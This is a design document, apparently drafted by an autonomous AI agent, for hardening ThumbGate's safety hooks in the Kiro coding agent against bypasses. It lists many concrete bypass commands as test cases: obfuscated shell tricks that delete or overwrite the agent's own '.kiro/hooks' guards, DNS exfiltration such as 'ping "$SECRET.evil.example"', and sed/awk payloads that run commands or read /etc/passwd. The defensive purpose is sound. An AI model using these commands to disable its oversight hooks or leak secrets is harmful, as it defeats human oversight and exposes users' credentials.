# Close Kiro Self-Protect & Gateway-Ping Exfiltration Bypasses

*   **Author:** Antigravity (CEO/CTO Autonomous Run, `c8cbfc9b-a510-4e90-9bb1-2924d1c40101`)
*   **Status:** In Review
*   **Date:** 2027-01-01

--------------------------------------------------------------------------------

## Overview

ThumbGate installs `PreToolUse` safety hooks in AI coding agents including **Kiro** (AWS's agentic IDE). In Kiro, ThumbGate stores its own hook configuration under `.kiro/hooks/` (which agents must never modify or delete), whereas sibling Kiro directories such as `~/.kiro/crew/` hold user/session keys (`token_signing.key`), `.kiro/steering/` holds generated lessons, and `.kiro/specs/` holds plans. Separate from Kiro self-protection, ThumbGate's shared shell baseline (`scripts/security-baseline.js`, rule `tg-sec-dns-exfiltration`) prevents DNS-tunneling data exfiltration where an agent substitutes secret files or environment variables into a hostname queried by `nslookup`/`dig`/`host`/`drill`/`ping` (`ping -c 1 "$SECRET.evil.example"`), while exempting harmless diagnostic `ping "$GW"` calls that read only a local router IP from `route`/`arp`/`ip route`/`netstat`/`networksetup`/`ipconfig`/`scutil`.

Post-merge verification on `main` (`cbb6176`) found two bypass sets introduced by merged PRs `#7280` (`4b2c6b4`, Linear `AGENT-5333`) and `#7281` (`5c7c2ce`, Linear `AGENT-5330` / prior gateway fix `AGENT-5267`):

1. **`self-protect-kiro-hooks` (`scripts/kiro-hook-gate.js`)**: `shellNamesKiroHooks(cmd)` checked raw literal tokens for `cd`/`pushd` and per-word `.kiro/...` segments before dequoting, while `SHELL_MUTATION_RE` only matched direct `.kiro` redirections. This missed quote/backslash splitting (`K=.ki""ro/crew`, `K=.ki\ro/crew`), variable assignment + traversal (`K=.kiro/crew; rm -rf "$K/../hooks"` or `"$K/$D$D/h*ks"`), shell redirections to indirect variables (`K=.kiro/hooks/tg.json; echo '{}' > "$K"`), `env -C` / `--chdir`, `for`/`select`/`while :; do read` loops, `find -exec`, `sh <<< '...'`, `xargs` placeholders (`-I{}`, `-I%`), and parameter stripping (`${K%/*}`, `dirname`/`realpath`/`readlink`). On unclosed quotes (`unclosed`), checking quote/backslash-stripped text also catches obfuscated mutators like `K=.ki""ro/hooks/tg.json; rm -rf "$K" "unclosed`.
2. **`tg-sec-dns-exfiltration` (`scripts/security-baseline.js`)**: In `evaluateSecurityBaseline` -> `checkNetwork`, `gwVarOk(v)` inspected only top-level `parseShell(rawCommand)` pipelines (`pipelines` vs nested subshells in `nested`) for simple `v=` and leading `read` commands, missing `GW+=...`, `GW[0]=...`, `printf -v GW`, attached `printf -v"$X"`, arithmetic commands (`(( (1), (GW = 2130706433) ))`, `(( GW++ ))`), array/scalar parameter-expansion assignments (`${GW[0]:=...}`, `${GW[@]:=}`), `for`/`select`, `while read`/`IFS=... read`, `mapfile`/`readarray`, and `eval`/`source`/namerefs. Inside command substitutions (`safeGwSub`), `parseShell` filter inspection missed trailing file operands hidden after `-e`/`--expression`/`--regexp`/`--source` (since `route` pipes via stdin, any file operand lets `grep`/`sed`/`gawk`/`cut`/`head` read arbitrary files), `ip -batch`/`-bhosts` and `arp -fethers`, `sed` execution/file commands (`1s/.*/id/e`, `/x/e id`, `r/etc/passwd`, `{w /tmp/out}`), and `awk` `getline`/`ENVIRON`/`system`, pipe execution (`print "id" | c`), or redirections (`print $2 > "/tmp/pwn"`).

--------------------------------------------------------------------------------

## The Problem

1. **Indirect tampering with `.kiro/hooks`**: Keeping `.kiro/crew` clean in the literal `.kiro` token while moving `..`, `hooks`, quotes/backslashes, or the target filename into variables, redirections (`> "$K"`), `env -C`, loops, or `xargs` lets a Kiro `shell` call bypass `selfProtectReason('shell', { command })` (`null` / exit `0`) and overwrite or delete ThumbGate hooks.
2. **Data exfiltration disguised as gateway `ping "$GW"`**: Passing `GW=$(route -n get default | ...)` anywhere in `ctx.rawCommand` allowed subsequent mutation (`+=`, `[0]=`, `printf -v`, `for`/`while read`, arithmetic) or unsafe filter invocations (`awk` `ENVIRON`/`getline`/pipes, `sed` `e`/`r`/`w`, `grep -e`/`gawk -e` file operands) to bypass `tg-sec-dns-exfiltration` and leak secrets over DNS queries.

--------------------------------------------------------------------------------

## Goals

*   Close all indirect Kiro self-protect bypasses: quote/backslash token splitting (`.ki""ro`, `.ki\ro`), variable assignment holding `.kiro` paths + `$`/redirection (`> "$K"`, `$K/../hooks`, `$K/$D$D`), parameter stripping (`${...}`), `dirname`/`realpath`/`readlink`, `env -C`/`--chdir` scoped to `.kiro` pipeline segments, `for`/`select`/`while ... read`, `find -exec`/`-execdir`, `sh -c`/`sh <<<`, and `xargs` placeholders, without false-positive blocks on unrelated `env -C` commands or direct `~/.kiro/crew` cleanup.
*   Fail closed in `gwVarOk(v)` (`scripts/security-baseline.js`) by collecting commands across both top-level `pipelines` and `nested` subshells (`collectAllCmds` returns `null` beyond 80 commands / 40 nested scripts, causing `gwVarOk` -> `false` -> `evaluateSecurityBaseline` returns `'deny'`) and rejecting all indirect variable writes (`+=`, array `[idx]=`, `printf -v`, `for`/`select`, `read`/`while read`/`mapfile`/`readarray`, `unset`, `let`, any `((` arithmetic command, `hasParamExpansionAssign` for `${v:=...}` / `${v[...]:=...}`, `eval`/`source`/namerefs).
*   Replace permissive filter checks in `safeGwSub` with an option-state parser (`parseFilterArgs`), a positive allowlist parser for `sed` clauses (`isSafeSedScript`: addresses + only `p`/`n`/`d`/`q`/`=` or `s` with `[gp0-9]*` flags), strict `awk` checking (`isSafeAwkProg`: unconditionally blocking `getline`, `ENVIRON`, `system`, `SYMTAB`, `PROCINFO`, `ARGV`, `ARGC`, `FILENAME`, `close`, `@load`/`@include`, `/dev/`, non-`||` pipes `|`, and `>` anywhere in the program while allowing regex escapes like `default\.gw`), and explicit `-b`/`-f`/`-batch`/`-file` rejection on gateway subcommands.
*   Preserve existing benign `AGENT-5267` gateway-ping and `.kiro/crew` workflows and pass all unit, CodeQL static analysis, changeset, package-budget, and PR-size gates.

## Non-Goals

*   Executing or symbolically evaluating `eval`, `source`, or dynamic arithmetic/namerefs inside gateway `ping` commands (all such calls fail closed with `'deny'`).
*   Changing `self-protect-kiro-hooks` behavior for Kiro `Write`/`Edit` file tool paths (already canonicalized via `path.posix.normalize`).

--------------------------------------------------------------------------------

## Critical User Journeys (CUJs)

### CUJ 1: Legitimate `~/.kiro/crew` maintenance
*   **Given**: A Kiro `shell` tool call mutates files under `~/.kiro/crew` or unrelated directories (e.g., `rm ~/.kiro/crew/token_signing.key`, `env -C ~/.kiro/crew rm token_signing.key`, `env -C /tmp rm foo && touch ~/.kiro/crew/bar`, `for f in ~/.kiro/crew/*.key; do rm "$f"; done`) without variable-held `.kiro` paths, `..`, `hooks`, path-stripping parameter expansion, or `xargs` replacement placeholders.
*   **When**: `selfProtectReason('shell', { command })` executes.
*   **Then**: Returns `null` (allowed, exit `0`). (Note: `env -C "$HOME/.kiro/crew" rm token_signing.key` intentionally errs fail-closed if `$` appears in the same `env -C` segment.)

### CUJ 2: Indirect `.kiro/hooks` tampering attempt
*   **Given**: A Kiro `shell` command uses indirect `.kiro` mutations (`K=.ki""ro/crew; rm -rf "$K/../hooks"`, `K=.ki\ro/crew; rm -rf "$K/../hooks"`, `K=.kiro/hooks/tg.json; echo "{}" > "$K"`, `K=~/.kiro/crew; D=.; rm -rf "$K/$D$D/h*ks"`, `env -C ~/.kiro/crew rm -rf ../hooks`, `for p in .kiro/crew; do rm -rf "$p/../hooks"; done`, `while :; do read -r p; rm -rf "$p/../hooks"; done <<< .kiro/crew`, `echo ~/.kiro/crew | xargs -I{} rm -rf {}/../hooks`, `sh <<< "rm -rf ~/.kiro/hooks"`).
*   **When**: `selfProtectReason('shell', { command })` executes.
*   **Then**: Returns `SELF_PROTECT_REASON` (`self-protect-kiro-hooks`, blocked exit `2`).

### CUJ 3: Safe local gateway ping vs DNS exfiltration
*   **Given**: Valid gateway diagnostics (`GW=$(route -n get default | awk '/gateway:/{print $2}') && ping -c 2 "$GW"`, `awk '/default\.gw/{print $2}'`) vs exfiltration variants (`GW+=...`, `GW[0]=...`, `printf -v GW`, `printf -v"$X"`, `(( GW = 1 ))`, `unset GW; : "${GW:=...}"`, `for`/`while read`, `sed '1s/.*/id/e'`, `sed '/gateway/e id'`, `sed 'r/etc/passwd'`, `awk 'BEGIN{print ENVIRON[...]}'`, `awk 'BEGIN{c="sh"; print "id" | c}'`, `grep -eroot '/etc/passwd'`, `ip -batch hosts route`, `arp -fethers`).
*   **When**: `evaluateSecurityBaseline` runs `checkNetwork`.
*   **Then**: Benign gateway ping returns `'allow'`; all exfiltration variants return `'deny'` (`tg-sec-dns-exfiltration`).

--------------------------------------------------------------------------------

## Technical Plan (Architecture)

1. **`scripts/kiro-hook-gate.js`**:
   *   `stripLineContinuations(cmd)` removes `\\\r?\n` line continuations everywhere outside single quotes while tracking `inAnsiC` (`endsWithUnescapedDollar(out)` when opening `'`) and `inDouble` (directly on unescaped `"` because `\\.` escapes already advance `i`) so `echo "\\"`, `$'a"b'`, `echo \$'a\nb'`, and `$\<newline>'...'` keep quote state exact. `tokenizeShellWords(normRaw)` unifies `$"..."` into the double-quote path, decodes ANSI-C `$'...'` escapes including `\Uxxxxxxxx` (guarded `<= 0x10ffff`) via `decodeAnsiCEscapes`, and sets `unclosed = true` on unterminated quotes.
   *   Normalize backslash-escaped alphanumeric/dot/slash tokens (`rawWord.replace(/\\([A-Za-z0-9._/-])/g, '$1')`) both on `dequoted` and on every word checked by `shellNamesKiroHooks`, closing direct obfuscations (`rm -rf .ki\ro/hooks`, `rm -rf .k\iro/hooks`, `K=.ki""ro/crew`, `$'\x2ekiro/hooks'`, `$'\U0000002ekiro/hooks'`, `$\n'\x2ekiro/hooks'`, `$".ki\\\nro/hooks"`) while preserving segment wildcard/backslash checks.
   *   `hasUnescapedKiroTargetIndirection(normRaw, dequoted)` checks both `normRaw` and `dequoted` whenever `.kiro` matches a word boundary (`kiroAtBoundary` including `{`/`}` brace delimiters):
       *   Inline script/heredoc/eval runners (`| sh`, `sh -c`, `sh <<<`, `python -c`, `node -e`, `ruby -e`, `perl -e`, `eval`, `source`).
       *   Strict $O(n)$ `hasParamExpansionModifier(cmd)` scan (`indexOf('${')` checking `#%/:` up to `}`, advancing `pos = j - 2` whenever `j > pos + 2` across `\n`, `}`, or EOF so repeated unclosed or `}`-closed `${` sequences never backtrack), `dirname`/`realpath`/`readlink`, `..` alongside `$`/`` ` ``, OR any scalar/indexed/append/quoted/multiline array variable assignment holding a `.kiro` path (`hasKiroVarAssignment`: single-pass quote-aware and parenthesis-depth-aware scanner checking `[A-Za-z_]\w*(?:\[...\])?\+?=` through the matching delimiter, handling `"a ~/.kiro/h*ks"` and `( "a)b" ~/.kiro/h*ks )`) paired with `$`/`` ` ``; plus `read`/`mapfile`/`readarray`/`printf -v` paired with `$`/`` ` ``.
       *   `hasHooksOrBareKiro` matches `\bhooks\b`, `.kiro` with optional trailing slash at boundary (`\.kiro[\\/]?(?=$|[\s;|&'"`<>},)])`, catching `cd ~/.kiro/`, `for p in ~/{x,.kiro}`, and `cd ~/{.kiro,x}`), or direct `.kiro/` child wildcards (`\.kiro[\\/]+[*?[\]{}]`, catching `for p in ~/.kiro/*`) without matching `.kiro/crew/*.key`.
       *   Per-segment linear scan (`segs = dequoted.split(/[;\n\r|&()]+/)`) for `cd`/`pushd`/`env -C`/`--chdir`/`find -exec(dir)` within segments naming `.kiro` (keeping unrelated `env -C /tmp rm foo && touch ~/.kiro/crew/bar` allowed), plus `sawKiroCd`/`sawKiroEnv` flags catching later `cd`/`env -C` across segments.
       *   `xargs` paired with `..`/placeholders/`hooks`/`$`/`-I`/`--replace`, and `for`/`select`/`while`/`until` loops paired with `..`, `hooks`/bare `.kiro/`, or `hasUnsafeLoopVar` (multiple `$` expansions, `$p/...` path/glob expressions in the loop body, or accompanying variable assignments like `D=.; for p in ~/.kiro/crew; do rm -rf "$p/$D$D/h*ks"; done`, while keeping simple `for f in ~/.kiro/crew/*.key; do rm "$f"; done` allowed).
   *   In `selfProtectReason`, match either `SHELL_MUTATION_RE` OR `SHELL_REDIRECT_MUTATION_RE` (`\d*>>?|<>` targeting non-`/dev/null`, non-fd endpoints) after strips of `/dev/null` redirections whenever `shellNamesKiroHooks(c)` is true (`unclosed` checks `decodeAnsiCEscapes(normRaw.replace(/["']/g, ''))` against `/\.kiro/i`).

2. **`scripts/security-baseline.js` (`checkNetwork`, `tg-sec-dns-exfiltration`)**:
   *   `collectAllCmds(src)`: BFS queue across `parseShell` `pipelines` and `nested` sub-scripts up to 80 commands / 40 nested items (`null` fail-closed on overflow).
   *   `gwVarOk(v)` / `writesTargetVar(c, v)`: skips nested-subscript prefixes (`X[a[0]]=1`), `do`, `--`, and `command`/`builtin`/`time` flags (`-p`/`-v`/`-V`) as well as `exec` options (`-c`, `-l`, `-a <name>`) in `commandHeadAfterPrefixes`; fails closed when `read`/`mapfile`/`readarray` uses dynamic `c.dyn` targets (`read -r "$X"`); rejects `unset`, `let`, any arithmetic `((` / `$[` block (`raw.includes('((') || raw.includes('$[')`), and `${v...:=...}` / `${v...=...}` via balanced-bracket scanning in `hasParamExpansionAssign`, plus `eval`/`source`/`.`/`declare -n`/`local -n`/`typeset -n`; flags every write to `v` via scalar/array assignment (`v=`, `v+=`, `v[...]=`, `v[...]+=`), `read`/`mapfile`/`readarray`, `printf -v`, and `for`/`select`; requires every hit to equal single-word `${v}=${DYN}` backed by `safeGwSub(c.subs[0])`.
   *   `safeGwSub(s)`: rejects combined/single/double-dash `-b`/`-f`/`-batch`/`-file` flags (`/^-[a-zA-Z0-9]*[fb]|^--?(?:file|batch)/i`) on `hw`, validates filter commands via `parseFilterArgs(c)` (forbidding file operands after `-e`/`--expression`/`--regexp`/`--source`, forbidding `gawk -W` option injection, and forbidding unescaped `\.[a-z]{2,}\b` while allowing `default\.gw`), `isSafeSedScript(script)` (positive clause allowlist), and `isSafeAwkProg(prog)` (unconditionally rejecting `getline`, `ENVIRON`, `system`, `SYMTAB`, `PROCINFO`, `ARGV`, `ARGC`, `FILENAME`, `close`, `@load`/`@include`, `/dev/`, `>`, and any single `|` outside `||`).

--------------------------------------------------------------------------------

## Alternatives Considered

### Alternative A: Revert `#7280` and `#7281`
*   **Pros**: Minimal code delta.
*   **Cons**: Restores false-positive blocks against `~/.kiro/crew` (`AGENT-5333`) and safe local gateway `ping` (`AGENT-5330` / `AGENT-5267`).
*   **Reason for Rejection**: Rejected by author: targeted hardening eliminates bypasses while preserving user workflows.

### Alternative B: Regex-only patching without structural tokenization or positive allowlists
*   **Pros**: Fewer helper functions.
*   **Cons**: Multi-delimiter `sed` clauses, nested `awk` string/regex contexts, and nested bash quote/escape unescaping cannot be verified safely with regexes alone and risk CodeQL `js/polynomial-redos`.
*   **Reason for Rejection**: Rejected by author: linear scanners and option state machines provide predictable complexity and complete coverage.

--------------------------------------------------------------------------------

## Risks & Mitigations

*   **Shell parser divergence (`zsh`/`bash` vs `parseShell` / `tokenizeShellWords`)**: Unusual parameter-expansion or indirect-expansion (`eval`/`${!ref}`) forms cannot be resolved statically without executing shell code. Mitigation: `gwVarOk` fails closed (`false` -> `'deny'`) on `eval`, `source`, `.`, namerefs, arithmetic `(( ... = ))`, dynamic `printf -v`, `unset`, and overflow above 80 commands / 40 nested scripts; `shellNamesKiroHooks` fails closed on unclosed quotes, parameter stripping, and variable-held `.kiro` paths.
*   **Fail-closed false positives**: Legitimate scripts that pair `env -C` with `$HOME` inside the exact `.kiro` segment (`env -C "$HOME/.kiro/crew" rm x`) or write complex multi-branch `awk`/`sed` gateway extractors are conservatively blocked/denied. Mitigation: direct paths (`rm ~/.kiro/crew/...`) and standard `route`/`ip`/`netstat`/`ipconfig` + simple `awk`/`sed`/`grep`/`cut`/`head` pipelines remain allowed and covered by positive regression tests.
*   **Regex backtracking (`ReDoS`)**: Static checks can hit polynomial runtime on crafted strings. Mitigation: `isSafeSedScript` and `isSafeAwkProg` use linear single-pass character scanners checked by `scripts/codeql-preflight.js`.

--------------------------------------------------------------------------------

## Detailed Implementation Plan

### Target Files to Create/Modify

#### 1. `scripts/kiro-hook-gate.js` (Modify)
*   **Type / Scope**: Kiro PreToolUse security gate (`self-protect-kiro-hooks`).
*   **Proposed Changes**: Add `tokenizeShellWords`, `hasUnescapedKiroTargetIndirection`, dequoted `.kiro` detection, and `SHELL_REDIRECT_MUTATION_RE` handling in `shellNamesKiroHooks` and `selfProtectReason`.

#### 2. `scripts/security-baseline.js` (Modify)
*   **Type / Scope**: Baseline security engine (`checkNetwork`, `tg-sec-dns-exfiltration`).
*   **Proposed Changes**: Add `collectAllCmds`, `isSafeSedScript`, `isSafeAwkProg`, `parseFilterArgs`, `commandHeadAfterPrefixes`, `writesTargetVar`, and hardened `safeGwSub`/`gwVarOk`.

#### 3. `tests/kiro-hooks.test.js` & `tests/security-baseline.test.js` (Modify)
*   **Type / Scope**: Unit/regression tests.
*   **Proposed Changes**: Add regression suites covering all Kiro indirect bypasses, `env -C`/loop benign controls, ping variable/array/printf/arithmetic/filter bypasses, `sed`/`awk`/`ip`/`arp` edge cases, and escaped regex controls (`default\.gw`).

### Verification Plan (Acceptance Criteria)

*   **Regression Tests**: `node --test tests/kiro-hooks.test.js` (all pass, 0 fail), `npm run test:security-baseline` (all pass, 0 fail).
*   **Static Analysis (CodeQL local preflight)**: `node scripts/codeql-preflight.js --base origin/main --head HEAD` passes with 0 errors and 0 warnings (ensuring no ReDoS or injection patterns).
*   **Release / Bundle Integrity**: `GITHUB_BASE_REF=main npm run changeset:check`, `node scripts/pr-size-check.js --base origin/main --head HEAD`, and `node --test tests/package-budget.test.js tests/package-boundary.test.js tests/public-bundle-ratchet.test.js` (ensuring tarball size/file count remain within PR budget receipts) all exit 0.
*   **Design Gate**: `node scripts/design-review-gate.js verify docs/designs/2027-01-01-kiro-and-ping-bypass-fixes.md` and `PR_BODY="Design-Doc: docs/designs/2027-01-01-kiro-and-ping-bypass-fixes.md" node scripts/design-review-gate.js check --base origin/main --head HEAD` exit 0.

--------------------------------------------------------------------------------

*Drafted with Elephant-Goldfish Model (EGM)*
